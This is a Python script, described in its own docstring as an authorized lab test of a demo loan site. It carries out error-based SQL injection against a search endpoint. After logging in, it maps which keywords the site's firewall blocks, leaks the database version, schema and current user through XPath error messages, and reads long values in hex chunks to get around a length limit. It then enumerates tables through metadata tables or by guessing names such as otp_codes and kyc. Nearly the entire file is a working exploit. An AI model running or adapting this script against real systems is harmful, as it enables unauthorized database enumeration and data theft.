#!/usr/bin/env python3
"""Authorized lab: WAF keyword map + schema/table enumeration via error-based SQLi.
Target s15 FlexiCred (demo/synthetic data). Auth: sarthi.darji8 (real account).
Paced with delays to avoid overloading the demo box."""
import subprocess, json, urllib.parse, re, time, sys

IP = "203.0.113.10"; H = "s15.loan.flexicred.world"; JAR = "/tmp/recon2.jar"
DELAY = 0.8
SENT = "3c4e554c4c3e"  # <NULL> hex marker

def curl(a, t=25):
    try: return subprocess.run(a, capture_output=True, text=True, timeout=t).stdout
    except Exception: return ""

def login():
    curl(["curl","-sk","-m","20","-c",JAR,"--resolve",f"{H}:443:{IP}","-H","content-type: application/json",
          "-d",json.dumps({"username":"sarthi.darji8","password":"REDACTED_PASSWORD","admin":False}),
          f"https://{H}/api/auth/login"])

def raw(q):
    time.sleep(DELAY)
    out = curl(["curl","-sk","-m","20","--path-as-is","--resolve",f"{H}:443:{IP}","-b",JAR,
                "-o","-","-w","\n%{http_code}", f"https://{H}/api/requests/search?q="+urllib.parse.quote(q, safe='')])
    body,_,code = out.rpartition("\n"); return code.strip(), body

def leak(expr):
    code, body = raw(f"x' ORDER BY (SELECT EXTRACTVALUE(1,CONCAT(0x7e,{expr})))#")
    if code == "403": return ("WAF", None)
    m = re.search(r"XPATH syntax error: '~?([^']*)'", body)
    if m: return ("LEAK", m.group(1))
    if code == "500": return ("SQL500", None)
    return (code, None)

def cell(expr):
    """Read a possibly-long string value via hex + chunked SUBSTRING (bypasses 32-char XPATH cap)."""
    out = ""; off = 0; CH = 24
    while True:
        tag, val = leak(f"(SELECT SUBSTRING(HEX(IFNULL(({expr}),0x{SENT})),{off+1},{CH}))")
        if tag != "LEAK": return f"[{tag}]"
        h = val.replace("~", "")
        if h == "": break
        out += h
        if len(h) < CH: break
        off += CH
    try: s = bytes.fromhex(out).decode("utf-8","replace")
    except Exception: return "[HEXERR]"
    return None if s == "<NULL>" else s

def main():
    login()
    print("### PART 1 — WAF keyword map on GET /api/requests/search (does the token reach the DB?) ###", flush=True)
    toks = ["@@version","version()","database()","schema()","current_user()","user()",
            "information_schema","table_name","table_schema","UNION","SELECT","FROM","WHERE",
            "GROUP_CONCAT","SUBSTRING","HEX","LIMIT","EXTRACTVALUE","UPDATEXML","sleep(0)","0x7e"]
    for t in toks:
        code,_ = raw("Demo'/**/"+t+"-- -")
        print(f"  {t:20} -> {'BLOCKED(403)' if code=='403' else 'allowed('+code+')'}", flush=True)

    print("\n### PART 2 — current DB / version (error-based) ###", flush=True)
    for label, expr in [("@@version","@@version"), ("database()","database()"),
                        ("schema()","schema()"), ("current_user","current_user()")]:
        print(f"  {label:14} -> {leak(expr)}", flush=True)

    # Decide schema name: prefer leaked database(), else known shop_s15
    tag, db = leak("database()")
    SCHEMA = db if tag == "LEAK" and db else "shop_s15"
    print(f"\n[schema in use] {SCHEMA}", flush=True)

    print("\n### PART 3 — enumerate tables that EXIST ###", flush=True)
    # (a) try information_schema
    tag, cnt = leak(f"(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=0x{SCHEMA.encode().hex()})")
    if tag == "LEAK" and cnt and cnt.isdigit():
        n = int(cnt); print(f"  information_schema OK — {n} tables in {SCHEMA}:", flush=True)
        for i in range(n):
            name = cell(f"SELECT table_name FROM information_schema.tables WHERE table_schema=0x{SCHEMA.encode().hex()} LIMIT {i},1")
            print(f"    [{i}] {name}", flush=True)
        return
    print(f"  information_schema.tables COUNT -> {tag}/{cnt}; trying mysql.innodb_table_stats", flush=True)
    # (b) fallback: innodb_table_stats
    tag, cnt = leak(f"(SELECT COUNT(*) FROM mysql.innodb_table_stats WHERE database_name=0x{SCHEMA.encode().hex()})")
    if tag == "LEAK" and cnt and cnt.isdigit():
        n = int(cnt); print(f"  innodb_table_stats OK — {n} tables:", flush=True)
        for i in range(n):
            name = cell(f"SELECT table_name FROM mysql.innodb_table_stats WHERE database_name=0x{SCHEMA.encode().hex()} LIMIT {i},1")
            print(f"    [{i}] {name}", flush=True)
        return
    print(f"  innodb_table_stats -> {tag}/{cnt}; falling back to name guessing", flush=True)
    # (c) fallback: confirm guessed table names
    guesses = ["loan_requests","customers","users","officers","admins","notifications",
               "documents","applications","audit_log","sessions","otp_codes","accounts",
               "repayments","loans","kyc","roles","config"]
    for g in guesses:
        tag, c = leak(f"(SELECT COUNT(*) FROM {SCHEMA}.{g})")
        if tag == "LEAK":
            print(f"    EXISTS {g:16} rows={c}", flush=True)

if __name__ == "__main__":
    main()
